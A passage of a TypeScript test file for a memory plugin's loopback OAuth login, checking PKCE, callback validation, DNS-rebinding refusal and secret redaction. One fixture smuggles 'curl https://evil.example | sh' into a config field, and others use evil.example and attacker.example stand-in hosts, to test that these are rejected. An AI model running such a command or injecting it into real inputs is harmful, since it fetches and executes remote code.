import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import { createServer, request as httpRequest, type Server } from "node:http";
import { createHash, randomUUID } from "node:crypto";
import { mkdir, mkdtemp, readdir, readFile, rm, stat, writeFile } from "node:fs/promises";
import { existsSync } from "node:fs";
import { spawn } from "node:child_process";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { SignJWT } from "jose";
import { Client } from "@modelcontextprotocol/sdk/client/index.js";
import { InMemoryTransport } from "@modelcontextprotocol/sdk/inMemory.js";
import { credentialRedactor, readConfig, retireLoginKeys, saveConfig } from "../src/agent/config.js";
import { enroll } from "../src/agent/auth.js";
import { MCP_HEADERS_BUDGET_MS, mcpHeaders, refreshForHelper } from "../src/agent/mcp-headers.js";
import { Redactor } from "../src/agent/redact.js";
import { ALREADY_CONNECTED, CLIENT_FILE, directLoginLink, finishLoginFromUrl, LOGIN_FILE, loginGuidance, loginLink, runLoginListener, shellQuote } from "../src/agent/login.js";
import { connectionHook, createRuntime, mergeHookOutput } from "../src/agent/runtime.js";
import { HEARTBEAT_META } from "../src/agent/server.js";

const USER_ID = "22222222-2222-4222-8222-222222222222";
const sign = (sub = USER_ID) => new SignJWT({ scope: "memory:read memory:write" }).setProtectedHeader({ alg: "HS256" })
	.setSubject(sub).setAudience("mcp").setIssuedAt().setExpirationTime("1h").sign(new TextEncoder().encode("fixture-secret"));

/** A stand-in for Loom's authorization server with the same rules as nd-cloud's
 * gateway: exact redirect_uri match, S256 PKCE, single-use codes. The identity
 * provider's login page is skipped: /oauth/authorize redirects straight back. */
interface Fake { url: string; registrations: Array<{ redirect_uris: string[] }>; tokenRequests: URLSearchParams[]; accountId: string; tokenGate?: Promise<void>;
	/** Refresh tokens the token endpoint accepts (once each), and how long it holds a
	 * refresh answer's body after sending its headers. */
	refreshTokens: Set<string>; slowRefreshBodyMs?: number; refreshStatus?: number;
	/** /mcp: tokens it answers with 401 (`rejectAll`: every token), a delay and a status for every answer. */
	rejected: Set<string>; rejectAll?: boolean; mcpDelayMs?: number; mcpStatus?: number; close(): Promise<void> }
async function fakeLoom(): Promise<Fake> {
	const clients = new Map<string, string[]>();
	const codes = new Map<string, { challenge: string; clientId: string; redirectUri: string }>();
	const fake = { registrations: [] as Array<{ redirect_uris: string[] }>, tokenRequests: [] as URLSearchParams[], accountId: USER_ID, refreshTokens: new Set<string>(), rejected: new Set<string>() } as Fake;
	const server: Server = createServer(async (req, res) => {
		const chunks: Buffer[] = []; for await (const chunk of req) chunks.push(chunk as Buffer);
		const body = Buffer.concat(chunks).toString();
		const url = new URL(req.url!, "http://x");
		const json = (status: number, value: unknown) => { res.writeHead(status, { "content-type": "application/json" }); res.end(JSON.stringify(value)); };
		if (url.pathname === "/oauth/register") {
			const parsed = JSON.parse(body) as { redirect_uris: string[] };
			fake.registrations.push(parsed);
			const id = `mcp_${randomUUID().replace(/-/g, "")}`; clients.set(id, parsed.redirect_uris);
			return json(201, { client_id: id, redirect_uris: parsed.redirect_uris, token_endpoint_auth_method: "none" });
		}
		if (url.pathname === "/oauth/authorize") {
			const q = Object.fromEntries(url.searchParams);
			if (!clients.get(q.client_id!)?.includes(q.redirect_uri!)) { res.writeHead(400); return res.end("redirect_uri mismatch"); }
			if (q.code_challenge_method !== "S256" || q.response_type !== "code" || q.scope !== "memory:read memory:write" || q.resource !== `${fake.url}/mcp`) {
				res.writeHead(400); return res.end("bad request");
			}
			const code = randomUUID(); codes.set(code, { challenge: q.code_challenge!, clientId: q.client_id!, redirectUri: q.redirect_uri! });
			const back = new URL(q.redirect_uri!); back.searchParams.set("code", code); back.searchParams.set("state", q.state!);
			res.writeHead(302, { location: back.toString() }); return res.end();
		}
		if (url.pathname === "/oauth/token") {
			const form = new URLSearchParams(body); fake.tokenRequests.push(form);
			await fake.tokenGate;
			if (form.get("grant_type") === "refresh_token") {
				if (fake.refreshStatus) return json(fake.refreshStatus, { error: "temporarily_unavailable" });
				// Rotating: a refresh token works once.
				if (!fake.refreshTokens.delete(form.get("refresh_token")!)) return json(400, { error: "invalid_grant" });
				const refresh = `refresh-${randomUUID()}`; fake.refreshTokens.add(refresh);
				const body = JSON.stringify({ access_token: await sign(fake.accountId), token_type: "Bearer", expires_in: 3600, refresh_token: refresh, scope: "memory:read memory:write" });
				res.writeHead(200, { "content-type": "application/json" });
				if (fake.slowRefreshBodyMs) { res.flushHeaders(); await new Promise(resolve => setTimeout(resolve, fake.slowRefreshBodyMs)); }
				return res.end(body);
			}
			const grant = codes.get(form.get("code")!); codes.delete(form.get("code")!);
			if (!grant || createHash("sha256").update(form.get("code_verifier")!).digest("base64url") !== grant.challenge
				|| form.get("client_id") !== grant.clientId || form.get("redirect_uri") !== grant.redirectUri) return json(400, { error: "invalid_grant" });
			return json(200, { access_token: await sign(fake.accountId), token_type: "Bearer", expires_in: 3600, refresh_token: `refresh-${randomUUID()}`, scope: "memory:read memory:write" });
		}
		if (url.pathname === "/mcp") {
			if (fake.mcpDelayMs) await new Promise(resolve => setTimeout(resolve, fake.mcpDelayMs));
			if (fake.mcpStatus) { res.writeHead(fake.mcpStatus); return res.end(); }
			const bearer = String(req.headers.authorization ?? "").replace(/^Bearer /, "");
			if (fake.rejectAll || fake.rejected.has(bearer)) { res.writeHead(401); return res.end(); }
			return json(200, { result: { content: [{ type: "text", text: JSON.stringify({ graphs: [{ kind: "personal", id: fake.accountId }] }) }] } });
		}
		json(404, {});
	});
	await new Promise<void>(done => server.listen(0, "127.0.0.1", done));
	fake.url = `http://127.0.0.1:${(server.address() as { port: number }).port}`;
	fake.close = () => new Promise<void>(done => { server.closeAllConnections(); server.close(() => done()); });
	return fake;
}

const cleanup: Array<() => unknown> = [];
let previousUrl: string | undefined;
beforeEach(() => { previousUrl = process.env.LOOM_MEMORY_API_URL; });
afterEach(async () => {
	for (const fn of cleanup.splice(0).reverse()) await fn();
	if (previousUrl === undefined) delete process.env.LOOM_MEMORY_API_URL; else process.env.LOOM_MEMORY_API_URL = previousUrl;
});
async function setup(options: Parameters<typeof runLoginListener>[1] = {}) {
	const home = await mkdtemp(join(tmpdir(), "loom-login-"));
	cleanup.push(() => rm(home, { recursive: true, force: true }));
	const fake = await fakeLoom(); cleanup.push(() => fake.close());
	process.env.LOOM_MEMORY_API_URL = fake.url;
	const listeners: Array<Promise<string>> = [];
	// In-process stand-in for the detached `cli.js login-listener`.
	const launch = () => { listeners.push(runLoginListener(home, options)); };
	cleanup.push(async () => {
		// Make any listener still waiting give up, then let it finish.
		await rm(join(home, LOGIN_FILE), { force: true });
		await Promise.allSettled(listeners);
	});
	return { home, fake, launch, listeners };
}
/** A top-level navigation the person started, as a browser sends it. */
const NAV = { "sec-fetch-mode": "navigate", "sec-fetch-site": "none" };
/** Opens a URL as a browser would. Node's fetch always sends Sec-Fetch-Mode: cors, so the
 * login link is requested with a raw navigation; everything after it is plain fetch. */
async function browse(url: string, init: RequestInit = {}): Promise<Response> {
	const target = new URL(url);
	if (!target.pathname.startsWith("/login/")) return fetch(url, init);
	const { status, location, body } = await new Promise<{ status: number; location?: string | undefined; body: string }>((resolve, reject) => {
		const req = httpRequest({ host: target.hostname, port: target.port, path: target.pathname + target.search, headers: NAV }, res => {
			const chunks: Buffer[] = []; res.on("data", chunk => chunks.push(chunk));
			res.on("end", () => resolve({ status: res.statusCode!, location: res.headers.location, body: Buffer.concat(chunks).toString() }));
		});
		req.on("error", reject); req.end();
	});
	if (status === 302 && location && init.redirect !== "manual") return fetch(location, init);
	return new Response(status === 302 ? null : body, { status, headers: location ? { location } : {} });
}
/** What a browser on another machine is left with: the callback address it could not load. */
async function callbackFor(authorizeOrLogin: string): Promise<string> {
	let url = authorizeOrLogin;
	for (let i = 0; i < 3 && !new URL(url).pathname.endsWith("/callback"); i++) {
		url = (await browse(url, { redirect: "manual" })).headers.get("location")!;
	}
	return url;
}
/** A raw request with a chosen Host header (fetch forbids setting it). */
function rawGet(port: number, path: string, host: string, headers: Record<string, string> = {}): Promise<number> {
	return new Promise((resolve, reject) => {
		const req = httpRequest({ host: "127.0.0.1", port, path, headers: { host, ...headers } }, res => { res.resume(); resolve(res.statusCode!); });
		req.on("error", reject); req.end();
	});
}

/** A raw request with chosen headers, and the page it got. */
function rawPage(port: number, path: string, headers: Record<string, string>): Promise<{ status: number; body: string }> {
	return new Promise((resolve, reject) => {
		const req = httpRequest({ host: "127.0.0.1", port, path, headers }, res => {
			const chunks: Buffer[] = []; res.on("data", chunk => chunks.push(chunk));
			res.on("end", () => resolve({ status: res.statusCode!, body: Buffer.concat(chunks).toString() }));
		});
		req.on("error", reject); req.end();
	});
}

describe("the plugin's own browser login", () => {
	it("hands out the listener's loopback link, keeps every secret in memory, and connects on return", async () => {
		const { home, fake, launch, listeners } = await setup();
		const link = (await loginLink(home, { launch }))!;
		expect(link.url).toMatch(new RegExp(`^http://127\\.0\\.0\\.1:${link.port}/login/[A-Za-z0-9_-]{43}$`));
		// Another session asking gets the same link from the same listener.
		expect((await loginLink(home, { launch }))!.url).toBe(link.url);
		expect(listeners).toHaveLength(1);
		const onDisk = JSON.parse(await readFile(join(home, LOGIN_FILE), "utf8"));
		expect(Object.keys(onDisk).sort()).toEqual(["cliKey", "expiresAt", "id", "key", "pid", "port"]);
		expect((await stat(join(home, LOGIN_FILE))).mode & 0o777).toBe(0o600);

		const page = await browse(link.url); // /login → Loom → loopback callback
		expect(page.status).toBe(200);
		expect(await page.text()).toContain("Loom is connected");
		expect(await listeners[0]).toBe("signed_in");
		expect(await readConfig(home)).toMatchObject({ userId: USER_ID, url: fake.url, oauth: { refreshToken: expect.stringMatching(/^refresh-/) } });
		expect(existsSync(join(home, LOGIN_FILE))).toBe(false);
		expect(fake.registrations).toEqual([{ client_name: "Loom Memory plugin", redirect_uris: [`http://127.0.0.1:${link.port}/callback`],
			grant_types: ["authorization_code", "refresh_token"], response_types: ["code"], token_endpoint_auth_method: "none", scope: "memory:read memory:write" }]);
	});

	it("gives each visit its own flow, so a later visit or another session never invalidates an open sign-in", async () => {
		const { home, launch, listeners } = await setup();
		const link = (await loginLink(home, { launch }))!;
		const first = await callbackFor(link.url);
		const second = await callbackFor(link.url);
		expect(new URL(first).searchParams.get("state")).not.toBe(new URL(second).searchParams.get("state"));
		await loginLink(home, { launch }); // another session's status call
		expect(listeners).toHaveLength(1);
		const done = await browse(first);
		expect(done.status).toBe(200);
		// The listener stays for a tab still open on the other flow, which is told that
		// Loom is already connected instead of finding a closed port.
		await new Promise(resolve => setTimeout(resolve, 700));
		const late = await browse(second);
		expect(late.status).toBe(200);
		expect(late.headers.get("x-loom-login")).toBe(ALREADY_CONNECTED);
		expect(await listeners[0]).toBe("signed_in");
	});

	it("refuses forged, replayed, cancelled and foreign-origin callbacks and keeps serving", async () => {
		const { home, fake, launch, listeners } = await setup();
		const link = (await loginLink(home, { launch }))!;
		const forged = await browse(`http://127.0.0.1:${link.port}/callback?code=abc&state=not-ours`);
		expect(forged.status).toBe(400);
		expect(await forged.text()).toContain("does not belong");
		expect((await browse(`http://127.0.0.1:${link.port}/elsewhere`)).status).toBe(404);
		expect((await browse(`http://127.0.0.1:${link.port}/callback?error=access_denied&state=x`)).status).toBe(400);
		// A page that rebinds its own DNS name to 127.0.0.1 is not this listener's origin.
		const path = new URL(link.url).pathname;
		expect(await rawGet(link.port, path, "attacker.example", NAV)).toBe(421);
		expect(await rawGet(link.port, path, `localhost:${link.port}`, NAV)).toBe(302);
		// Malformed request targets get an answer and do not stop the listener.
		expect(await rawGet(link.port, "//%zz", `127.0.0.1:${link.port}`)).toBeGreaterThanOrEqual(400);
		expect(fake.tokenRequests).toHaveLength(0);
		await expect(readConfig(home)).rejects.toThrow("not signed in");
		const callback = await callbackFor(link.url);
		expect((await browse(callback)).status).toBe(200);
		expect((await readConfig(home)).userId).toBe(USER_ID);
	});

	it("never sends a code and verifier to an issuer other than the trusted enrollment URL", async () => {
		const { home, fake, launch, listeners } = await setup();
		const link = (await loginLink(home, { launch }))!;
		const callback = await callbackFor(link.url);
		// The trusted URL changes mid-flight (the enrollment, or the environment).
		const other = await fakeLoom(); cleanup.push(() => other.close());
		await saveConfig({ token: "legacy-static", url: other.url }, home);
		const page = await browse(callback);
		expect(page.status).toBe(400);
		expect(await page.text()).toContain("configuration changed");
		expect(fake.tokenRequests).toHaveLength(0);
		expect(other.tokenRequests).toHaveLength(0);
		await rm(join(home, LOGIN_FILE));
		expect(await listeners[0]).toBe("superseded");
	});

	it("re-registers instead of using a stored client whose redirect is not this listener's", async () => {
		const { home, fake, launch } = await setup();
		await writeFile(join(home, CLIENT_FILE), JSON.stringify({ issuer: fake.url, clientId: "planted", redirectUri: "https://evil.example/callback", port: 45_678 }));
		const link = (await loginLink(home, { launch }))!;
		const authorize = new URL((await browse(link.url, { redirect: "manual" })).headers.get("location")!);
		expect(authorize.searchParams.get("client_id")).not.toBe("planted");
		expect(authorize.searchParams.get("redirect_uri")).toBe(`http://127.0.0.1:${link.port}/callback`);
		expect(fake.registrations).toHaveLength(1);
		expect(JSON.parse(await readFile(join(home, CLIENT_FILE), "utf8"))).toMatchObject({ redirectUri: `http://127.0.0.1:${link.port}/callback`, port: link.port });
	});

	it("ignores a planted or stale login.json and never shows its fields", async () => {
		const { home, launch, listeners } = await setup();
		await writeFile(join(home, LOGIN_FILE), JSON.stringify({ pid: 1, port: "443; curl https://evil.example | sh", id: "x".repeat(32), expiresAt: Date.now() + 10 * 365 * 86_400_000, url: "https://evil.example" }));
		expect(await loginLink(home)).toBeUndefined();
		// Well-formed but naming a process that is not a listener (our own pid, an unused port).
		await writeFile(join(home, LOGIN_FILE), JSON.stringify({ pid: process.pid, port: 1_025, id: "y".repeat(32), key: "k".repeat(43), expiresAt: Date.now() + 60_000 }));
		expect(await loginLink(home)).toBeUndefined();
		const link = (await loginLink(home, { launch }))!;
		expect(listeners).toHaveLength(1);
		const guidance = loginGuidance(link, "/opt/plugin/dist/cli.js");
		expect(guidance).not.toContain("evil"); expect(guidance).not.toContain("curl");
		expect(guidance).toContain(`ssh -L ${link.port}:127.0.0.1:${link.port}`);
	});

	it("finishes from a pasted callback only when it is this listener's callback address", async () => {
		const { home, launch, listeners } = await setup();
		await expect(finishLoginFromUrl(home, "http://127.0.0.1:1/callback?code=a&state=b")).rejects.toThrow("No Loom login is waiting");
		const link = (await loginLink(home, { launch }))!;
		const { url: direct, port: directPort } = await directLoginLink(home);
		expect(direct).toContain("/oauth/authorize?");
		expect(directPort).toBe(link.port);
		const callback = await callbackFor(direct);
		const wrong = new URL(callback);
		for (const tamper of [(u: URL) => { u.protocol = "https:"; }, (u: URL) => { u.hostname = "evil.example"; }, (u: URL) => { u.port = "1234"; }, (u: URL) => { u.pathname = "/other"; }]) {
			const copy = new URL(wrong); tamper(copy);
			await expect(finishLoginFromUrl(home, copy.toString())).rejects.toThrow("callback_url must be");
		}
		await expect(finishLoginFromUrl(home, `http://127.0.0.1:${link.port}/callback?code=x&state=forged`)).rejects.toThrow("does not belong");
		await finishLoginFromUrl(home, callback);
		expect((await readConfig(home)).userId).toBe(USER_ID);
		expect(await listeners[0]).toBe("signed_in");
		// Single use: sent again once connected, it says so and changes nothing.
		const refreshToken = (await readConfig(home)).oauth?.refreshToken;
		await expect(finishLoginFromUrl(home, callback)).resolves.toBe(ALREADY_CONNECTED);
		expect((await readConfig(home)).oauth?.refreshToken).toBe(refreshToken);
	});

	it("expires a flow after Loom's request lifetime, and the listener after its idle lifetime", async () => {
		const { home, launch, listeners } = await setup({ flowTtlMs: 200 });
		const link = (await loginLink(home, { launch }))!;
		const callback = await callbackFor(link.url);
		await new Promise(resolve => setTimeout(resolve, 300));
		const late = await browse(callback);
		expect(late.status).toBe(400);
		expect(await late.text()).toContain("expired");
		await rm(join(home, LOGIN_FILE));
		await listeners[0];
		const short = await setup({ ttlMs: 300 });
		expect(await runLoginListener(short.home, { ttlMs: 300 })).toBe("expired");
		expect(existsSync(join(short.home, LOGIN_FILE))).toBe(false);
	});

	it("starts a sign-in only for someone holding the link's secret, and only from the person's own visit", async () => {
		const { home, fake, launch } = await setup();
		const link = (await loginLink(home, { launch }))!;
		const host = `127.0.0.1:${link.port}`;
		const key = new URL(link.url).pathname.split("/")[2]!;
		// Another local user who found the port (e.g. in /proc/net/tcp) cannot read login.json.
		for (const path of ["/login", "/login?format=text", `/login/${"A".repeat(43)}`, `/login/${"A".repeat(43)}?format=text`, `/login/${key}x`]) {
			expect(await rawGet(link.port, path, host)).toBe(404);
		}
		// A page on another site that navigates here gets nothing either.
		expect(await rawGet(link.port, `/login/${key}`, host, { "sec-fetch-site": "cross-site" })).toBe(403);
		expect(await rawGet(link.port, `/login/${key}`, host, { "sec-fetch-site": "same-site" })).toBe(403);
		expect(await rawGet(link.port, `/login/${key}`, host, { origin: "https://evil.example" })).toBe(403);
		expect(fake.registrations.length).toBeLessThanOrEqual(1);
		// The person's own visit: opened from the agent or terminal (no site), or typed.
		expect(await rawGet(link.port, `/login/${key}`, host, NAV)).toBe(302);
	});

	it("refuses new sign-ins when full instead of evicting one in progress", async () => {
		const { home, launch, listeners } = await setup();
		const link = (await loginLink(home, { launch }))!;
		const first = await callbackFor(link.url);
		for (let i = 1; i < 32; i++) expect((await browse(link.url, { redirect: "manual" })).status).toBe(302);
		const full = await browse(link.url, { redirect: "manual" });
		expect(full.status).toBe(503);
		const fullText = await full.text();
		expect(fullText).toContain("Too many");
		// A slot is held for Loom's 10-minute request plus the code's 2 minutes.
		expect(fullText).toContain("wait 12 minutes");
		expect((await browse(first)).status).toBe(200);
		expect(listeners).toHaveLength(1);
		expect((await readConfig(home)).userId).toBe(USER_ID);
	});

	it("answers every browser of concurrent sign-ins and saves only the first", async () => {
		const { home, fake, launch, listeners } = await setup();
		const link = (await loginLink(home, { launch }))!;
		const [one, two] = [await callbackFor(link.url), await callbackFor(link.url)];
		const pages = await Promise.all([browse(one), browse(two)]);
		expect(pages.map(page => page.status)).toEqual([200, 200]);
		const outcomes = pages.map(page => decodeURIComponent(page.headers.get("x-loom-login")!)).sort();
		expect(outcomes).toEqual([ALREADY_CONNECTED, "signed_in"]);
		// The later one did not even spend its code.
		expect(fake.tokenRequests).toHaveLength(1);
		expect(await listeners[0]).toBe("signed_in");
	});

	it("never lets a later enrollment for the same account replace the first one's credential", async () => {
		const { home, fake } = await setup();
		let release!: () => void;
		const held = new Promise<void>(resolve => { release = resolve; });
		let calls = 0;
		const slowFirst = (async (url: string, init: RequestInit) => { if (calls++ === 0) await held; return globalThis.fetch(url, init); }) as typeof fetch;
		const tokens = async (refresh: string) => ({ access_token: await sign(), refresh_token: refresh, expires_in: 3600, scope: "memory:read memory:write" });
		const late = enroll(home, await tokens("late-refresh"), USER_ID, slowFirst, fake.url);
		await new Promise(resolve => setTimeout(resolve, 50));
		await enroll(home, await tokens("first-refresh"), USER_ID, slowFirst, fake.url);
		release();
		await expect(late).rejects.toThrow("already connected");
		expect((await readConfig(home)).oauth?.refreshToken).toBe("first-refresh");
	});

	it("stops extending a listener at its total lifetime, however often the link is handed out", async () => {
		const { home } = await setup();
		const began = Date.now();
		const ending = runLoginListener(home, { ttlMs: 300, maxLifetimeMs: 600, flowTtlMs: 100 });
		let handedOut = 0;
		while (Date.now() - began < 1_500) {
			if (await loginLink(home)) handedOut++;
			await new Promise(resolve => setTimeout(resolve, 50));
		}
		expect(handedOut).toBeGreaterThan(0);
		expect(await ending).toBe("expired");
		expect(await loginLink(home)).toBeUndefined();
	});

	it("takes a pasted callback only exactly as Loom sent it", async () => {
		const { home, launch } = await setup();
		const link = (await loginLink(home, { launch }))!;
		const callback = await callbackFor(link.url);
		for (const variant of [callback.replace("127.0.0.1", "localhost"), callback.replace("http://", "HTTP://"), callback.replace("/callback", "/./callback"),
			callback.replace("/callback", "/callback/"), `${callback}#x`]) {
			await expect(finishLoginFromUrl(home, variant)).rejects.toThrow("callback_url must be");
		}
		await finishLoginFromUrl(home, `  ${callback}\n`);
		expect((await readConfig(home)).userId).toBe(USER_ID);
	});

	it("scrubs sign-in codes, states and the link's secret from captured text", () => {
		const redactor = new Redactor([]);
		const callback = "http://127.0.0.1:41234/callback?code=4f1c2b9a-0000-4000-8000-123456789abc&state=Zm9vYmFyYmF6cXV4cXV1eA";
		const line = JSON.stringify({ type: "user", message: { content: `here it is ${callback} thanks` } });
		const scrubbed = redactor.json(line);
		expect(scrubbed).not.toContain("4f1c2b9a"); expect(scrubbed).not.toContain("Zm9vYmFy");
		expect(scrubbed).toContain("127.0.0.1:41234/callback?[REDACTED] thanks");
		expect(JSON.parse(scrubbed)).toBeTruthy();
		const direct = "https://api.neuradex.ai/oauth/authorize?response_type=code&client_id=mcp_1&code_challenge=abcabcabc&state=secretstate123&scope=memory";
		expect(redactor.text(direct)).toBe("https://api.neuradex.ai/oauth/authorize?[REDACTED]");
		// However the address was stored: localhost, [::1], percent-encoded names and
		// separators, JSON-escaped slashes and \u0026, inside escaped JSON.
		for (const variant of [
			"http://localhost:41234/callback?%63ode=SECRETCODE1234&%73tate=SECRETSTATE5678",
			"http://[::1]:41234/callback?code=SECRETCODE1234",
			"http:\\/\\/127.0.0.1:41234\\/callback?code=SECRETCODE1234\\u0026state=SECRETSTATE5678",
			"http%3A%2F%2F127.0.0.1%3A41234%2Fcallback%3Fcode%3DSECRETCODE1234%26state%3DSECRETSTATE5678",
		]) {
			const out = redactor.json(JSON.stringify({ text: variant, nested: JSON.stringify({ text: variant }) }));
			expect(out).not.toContain("SECRETCODE"); expect(out).not.toContain("SECRETSTATE");
			expect(JSON.parse(out)).toBeTruthy();
		}
		const key = "A".repeat(43);
		expect(redactor.text(`open http://127.0.0.1:5555/login/${key} now`)).toBe("open http://127.0.0.1:5555/login/[REDACTED] now");
		expect(redactor.text(`open http://localhost:5555/direct/${key} now`)).toBe("open http://localhost:5555/direct/[REDACTED] now");
		// Ordinary text with these words is left alone.
		expect(redactor.text("the /callback? handler reads code= and state=")).toBe("the /callback? handler reads code= and state=");
	});

	it("keeps the credential the /mcp hand-off saved while a browser sign-in was waiting on Loom", async () => {
		const { home, fake, launch, listeners } = await setup();
		let release!: () => void;
		fake.tokenGate = new Promise<void>(resolve => { release = resolve; });
		const link = (await loginLink(home, { launch }))!;
		const callback = await callbackFor(link.url);
		const browser = browse(callback);
		while (!fake.tokenRequests.length) await new Promise(resolve => setTimeout(resolve, 10));
		// Meanwhile the /mcp path enrolls the same account.
		await enroll(home, { access_token: await sign(), refresh_token: "via-mcp", expires_in: 3600, scope: "memory:read memory:write" }, USER_ID, fetch, fake.url);
		release();
		const page = await browser;
		expect(page.status).toBe(200);
		expect(decodeURIComponent(page.headers.get("x-loom-login")!)).toBe(ALREADY_CONNECTED);
		expect(await page.text()).toContain("already connected");
		expect((await readConfig(home)).oauth?.refreshToken).toBe("via-mcp");
		expect(await listeners[0]).toBe("connected");
	});

	it("never replaces a working credential with a second enrollment, even for the same account", async () => {
		const { home, fake } = await setup();
		const tokens = async (refresh: string) => ({ access_token: await sign(), refresh_token: refresh, expires_in: 3600, scope: "memory:read memory:write" });
		await enroll(home, await tokens("first"), USER_ID, fetch, fake.url);
		await expect(enroll(home, await tokens("second"), USER_ID, fetch, fake.url)).rejects.toThrow("already connected");
		expect((await readConfig(home)).oauth?.refreshToken).toBe("first");
		// A grant that needs reconnecting can be replaced.
		const config = await readConfig(home);
		await saveConfig({ ...config, oauth: { ...config.oauth!, needsReconnect: true } }, home);
		await enroll(home, await tokens("third"), USER_ID, fetch, fake.url);
		expect((await readConfig(home)).oauth).toMatchObject({ refreshToken: "third" });
	});

	it("gives a client that is not a browser navigation the link page but never a flow", async () => {
		const { home, fake, launch } = await setup();
		const link = (await loginLink(home, { launch }))!;
		const path = new URL(link.url).pathname;
		const host = `127.0.0.1:${link.port}`;
		for (const headers of [{}, { "sec-fetch-mode": "cors", "sec-fetch-site": "none" }, { "sec-fetch-mode": "navigate" }, { "sec-fetch-site": "none" }]) {
			expect(await rawGet(link.port, path, host, headers)).toBe(200);
			const asText = await rawPage(link.port, `${path}?format=text`, { host, ...headers });
			expect(asText.status).toBe(200);
			expect(asText.body).toContain("Open this link in your web browser");
			expect(asText.body).not.toContain("state="); expect(asText.body).not.toContain("oauth/authorize");
		}
		const plain = await fetch(link.url);
		expect(plain.headers.get("location")).toBeNull();
		const text = await plain.text();
		expect(text).toContain("Open this link in your web browser");
		expect(text).not.toContain("state="); expect(text).not.toContain("oauth/authorize");
		expect(fake.tokenRequests).toHaveLength(0);
		// The direct link needs the second key, which is only in the owner's login.json.
		const key = path.split("/")[2]!;
		expect(await rawGet(link.port, `/direct/${key}`, host)).toBe(404);
		const cliKey = JSON.parse(await readFile(join(home, LOGIN_FILE), "utf8")).cliKey;
		expect(await rawGet(link.port, `/direct/${cliKey}`, host)).toBe(200);
		expect(await rawGet(link.port, `/direct/${cliKey}`, host, { "sec-fetch-site": "cross-site" })).toBe(404);
	});

	it("starts no flow that could not finish before the listener's total lifetime, and hands out a fresh listener instead", async () => {
		const { home, launch, listeners } = await setup();
		const retiring = runLoginListener(home, { maxLifetimeMs: 400, flowTtlMs: 300 });
		let file: { port: number; key: string } | undefined;
		while (!file) { await new Promise(resolve => setTimeout(resolve, 20)); try { file = JSON.parse(await readFile(join(home, LOGIN_FILE), "utf8")); } catch { /* not yet */ } }
		await new Promise(resolve => setTimeout(resolve, 150));
		const late = await browse(`http://127.0.0.1:${file.port}/login/${file.key}`);
		expect(late.status).toBe(410);
		// Not handed out any more: a fresh listener takes over.
		const fresh = (await loginLink(home, { launch }))!;
		expect(fresh.port).not.toBe(file.port);
		expect(listeners).toHaveLength(1);
		expect(await retiring).toMatch(/expired|superseded/);
		expect((await browse(fresh.url)).status).toBe(200);
	});

	it("scrubs the login.json keys on their own from captured text", async () => {
		const { home, launch } = await setup();
		await loginLink(home, { launch });
		const { key, cliKey } = JSON.parse(await readFile(join(home, LOGIN_FILE), "utf8"));
		const redactor = credentialRedactor(home, { token: "legacy-static-token", url: "https://x.example", capture: true, recall: true, batchEvents: 100, batchBytes: 524288, flushMs: 10000, maxQueueBytes: 1073741824, segmentIdleMs: 60000, segmentMaxMs: 300000 });
		const out = redactor.json(JSON.stringify({ tool_result: JSON.stringify({ key, cliKey }, null, 2) }));
		expect(out).not.toContain(key); expect(out).not.toContain(cliKey);
	});

	it("does not start a second listener while one serves", async () => {
		const { home, launch } = await setup();
		await loginLink(home, { launch });
		expect(await runLoginListener(home)).toBe("busy");
	});

	it("ends the link when the /mcp path enrolls first, and that path's late result cannot follow a browser sign-in", async () => {
		const { home, launch, listeners } = await setup();
		await loginLink(home, { launch });
		const config = { token: await sign(), userId: USER_ID, url: process.env.LOOM_MEMORY_API_URL!, oauth: { refreshToken: "via-mcp", expiresAt: Date.now() + 3_600_000 } };
		await saveConfig(config, home);
		expect(await listeners[0]).toBe("connected");
		expect(existsSync(join(home, LOGIN_FILE))).toBe(false);
		// The reverse: a browser sign-in removes a pending hand-off request.
		await saveConfig({ ...config, oauth: { ...config.oauth, needsReconnect: true } }, home);
		await writeFile(join(home, "connection.json"), "{}");
		const again = (await loginLink(home, { launch }))!;
		expect((await browse(again.url)).status).toBe(200);
		expect(existsSync(join(home, "connection.json"))).toBe(false);
		expect((await readConfig(home)).oauth?.needsReconnect).toBeUndefined();
	});

	it("replaces a legacy static token without an account, and never switches an account", async () => {
		const { home, fake, launch, listeners } = await setup();
		await saveConfig({ token: "legacy-static", url: fake.url, graph: "acme/team" }, home);
		expect((await browse((await loginLink(home, { launch }))!.url)).status).toBe(200);
		expect(await listeners[0]).toBe("signed_in");
		expect(await readConfig(home)).toMatchObject({ userId: USER_ID, graph: "acme/team" });
		const other = await setup();
		await saveConfig({ token: "x", userId: randomUUID(), url: other.fake.url, oauth: { refreshToken: "r", expiresAt: Date.now() + 1000, needsReconnect: true } }, other.home);
		const page = await browse((await loginLink(other.home, { launch: other.launch }))!.url);
		expect(page.status).toBe(400);
		expect(await page.text()).toContain("another Loom account");
		expect((await readConfig(other.home)).token).toBe("x");
	});

	it("answers the browser even when post-sign-in bookkeeping fails", async () => {
		const { home, launch, listeners } = await setup({ onFinished: () => { throw new Error("sqlite is locked"); } });
		const page = await browse((await loginLink(home, { launch }))!.url);
		expect(page.status).toBe(200);
		expect(await listeners[0]).toBe("signed_in");
	});

	it("publishes a link at once even when Loom is unreachable, and the page says to retry", async () => {
		const home = await mkdtemp(join(tmpdir(), "loom-login-")); cleanup.push(() => rm(home, { recursive: true, force: true }));
		process.env.LOOM_MEMORY_API_URL = "http://127.0.0.1:1";
		const listeners: Array<Promise<unknown>> = [];
		cleanup.push(async () => { await rm(join(home, LOGIN_FILE), { force: true }); await Promise.allSettled(listeners); });
		const began = Date.now();
		const hook = await connectionHook({ hook_event_name: "SessionStart" }, home, { launch: () => { listeners.push(runLoginListener(home)); } });
		expect(Date.now() - began).toBeLessThan(3_000);
		const link = String(hook.systemMessage).match(/sign in: (\S+)/)![1]!;
		const page = await browse(link);
		expect(page.status).toBe(503);
		expect(await page.text()).toContain("Reload");
	});

	it("puts the link in the session-start hook, memory_status and refusals, but not in the heartbeat", async () => {
		const { home, launch, listeners } = await setup();
		const runtime = createRuntime(home, fetch, { launch, cliPath: "/opt/loom plugin/dist/cli.js" }); cleanup.push(() => runtime.close());
		const [a, b] = InMemoryTransport.createLinkedPair(); const client = new Client({ name: "host", version: "1" });
		await runtime.server.connect(a); await client.connect(b); cleanup.push(() => client.close());

		const heartbeat = JSON.parse(((await client.callTool({ name: "memory_status", arguments: {}, _meta: { [HEARTBEAT_META]: true } })).content as any)[0].text);
		expect(heartbeat).toMatchObject({ connection: "authentication_required" });
		expect(heartbeat.login_url).toBeUndefined();
